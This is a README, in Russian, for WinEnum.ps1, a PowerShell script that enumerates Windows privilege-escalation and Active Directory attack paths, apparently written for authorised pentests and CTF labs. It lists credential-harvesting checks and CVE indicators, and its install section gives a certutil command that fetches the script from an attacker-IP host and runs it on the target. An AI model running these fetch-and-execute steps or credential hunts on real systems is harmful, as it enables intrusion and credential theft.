# WinEnum

**Энумератор эскалации привилегий в Windows и Active Directory.**

<img width="1027" height="774" alt="image" src="https://github.com/user-attachments/assets/0940c613-d243-4eba-8910-e15b77358b11" />


---

## Описание

`WinEnum.ps1` — скрипт для перечисления Windows и Active Directory в рамках
**авторизованных пентестов** и **CTF/лабораторий**. Ищет классические векторы
LPE (привилегии токена, сервисы, задачи, реестр, креды, PS-история),
AD-векторы (Kerberoast, AS-REP, LAPS, RBCD, Shadow Credentials, делегирование,
dMSA, GPP decode) и детектируемые CVE (HiveNightmare, PrintNightmare, Zerologon,
noPac, BlueKeep, EternalBlue, BITS).

---

## Возможности

### Windows LPE

| Категория | Что проверяется |
|---|---|
| **Привилегии токена** | 11 опасных привилегий (`SeImpersonate`, `SeBackup`, `SeDebug`, `SeTcb` и др.). P/Invoke fallback если `whoami.exe` заблокирован |
| **Сервисы** | Unquoted service path, writable бинарники, слабые SDDL ACL (`DC`/`WD`/`WO`), writable ключи реестра |
| **Задачи** | Writable бинарники/скрипты. COM fallback через `Schedule.Service` (рекурсия по папкам) |
| **Драйверы** | Writable бинарники драйверов в System32 |
| **Процессы** | Writable бинарники, командные строки с паттернами кредов |
| **Реестр** | `AlwaysInstallElevated`, UAC off, `WDigest=1`, writable autorun, `Winlogon`, `AppInit_DLLs`, IFEO, COM hijack, `LocalAccountTokenFilterPolicy`, WSUS, pending reboot |
| **Креды** | `cmdkey`, unattend (с base64-декодом), PuTTY, KeePass, PFX, RDP DPAPI, Chrome/Firefox, WiFi (`key=clear`), WSL, DPAPI, SSH `authorized_keys` |
| **Юзер-папки** | Desktop/Downloads/Documents/OneDrive всех юзеров. Греп паролей, `.lnk` (PuTTY `-pw`), `.url` только если содержат креды |
| **Корзина** | Парсинг `$I` → восстановление оригинальных путей удалённых файлов |
| **PS-история** | Полный парсинг PSReadLine (своя + все юзеры). CRIT-находки с доказательством в той же строке |
| **Known apps** | XAMPP, NSClient++, BarracudaDrive, Argus DVR, Veyon, H2, Veeam, IIS, Exchange |
| **Root FS** | Кастомные папки в `C:\`, `C:\Users\Public`, `C:\temp`, `C:\scripts` и др. |
| **Сеть** | Localhost listeners (видны по умолчанию), non-standard external порты (HIGH), established connections, SMB shares (SMB+FS write check) |
| **Env** | Секреты в `$env:*` по паттерну `pass|pwd|secret|token|key|cred|api` |

### Active Directory

Всё через ADSI/LDAP — **RSAT не нужен**.

| Категория | Что проверяется |
|---|---|
| **Kerberoastable** | SPN у не-computer аккаунтов (self vs other разделены) |
| **AS-REPRoastable** | `DONT_REQ_PREAUTH` на включённых аккаунтах |
| **PASSWD_NOTREQD** | Включённые юзеры с флагом |
| **DONT_EXPIRE_PASSWORD** | Аккаунты с флагом |
| **adminCount=1** | Защищённые SDPROP (бывшие/текущие админы) |
| **krbtgt age** | Возраст пароля vs рекомендация MS 180 дней |
| **LAPS** | Legacy `ms-Mcs-AdmPwd` + new `msLAPS-Password` |
| **Description/info creds** | Пароли в полях описания |
| **RBCD** | `msDS-AllowedToActOnBehalfOfOtherIdentity` |
| **Shadow Credentials** | `msDS-KeyCredentialLink` |
| **Constrained delegation** | `msDS-AllowedToDelegateTo` |
| **Unconstrained delegation** | `uac & 0x80000` (кроме DC) |
| **Protocol Transition** | `uac & 0x1000000` |
| **dMSA / BadSuccessor** | `msDS-ManagedAccountPrecededByLink` |
| **SIDHistory** | Аккаунты с `sIDHistory` |
| **Deleted objects** | AD Recycle Bin (Tombstone-запрос) |
| **Trusts** | Все `trustedDomain` с направлением |
| **GPP cpassword** | SYSVOL + **AES-256-CBC декод** в `Groups.xml`, `Services.xml` и др. |
| **BUILTIN группы** | Administrators, Operators, RDP/RM Users, Event Log Readers, DnsAdmins и др. |

### CVE-детект

| CVE | Индикатор | Примечание |
|---|---|---|
| **CVE-2021-36934** HiveNightmare | ACL SAM/SYSTEM/SECURITY читаем `BUILTIN\Users` + VSS | Server 2025: пропатчен |
| **CVE-2021-34527** PrintNightmare | Spooler + нет `RestrictDriverInstallationToAdministrators=1` | Server 2022/2025: пропатчен по умолчанию |
| **CVE-2020-1472** Zerologon | DC + `FullSecureChannelProtection != 1` | Server 2019 UBR ≥ 1000: enforcement |
| **CVE-2021-42278** noPac | MAQ > 0 + проверка build DC через LDAP | Server 2022/2025: пропатчен |
| **CVE-2019-0708** BlueKeep | RDP + без NLA + build ≤ 7601 | Win7/Server 2008 R2 |
| **MS17-010** EternalBlue | SMBv1 + srv + build < 17763 | Server 2019+: пропатчен |
| **CVE-2020-0787** BITS | BITS + writable staging path | — |

---

## Установка

```bash
# На атакующей машине раздай файл
python3 -m http.server 80

# На цели
certutil -urlcache -split -f http://<attacker-ip>/WinEnum.ps1
. .\WinEnum.ps1
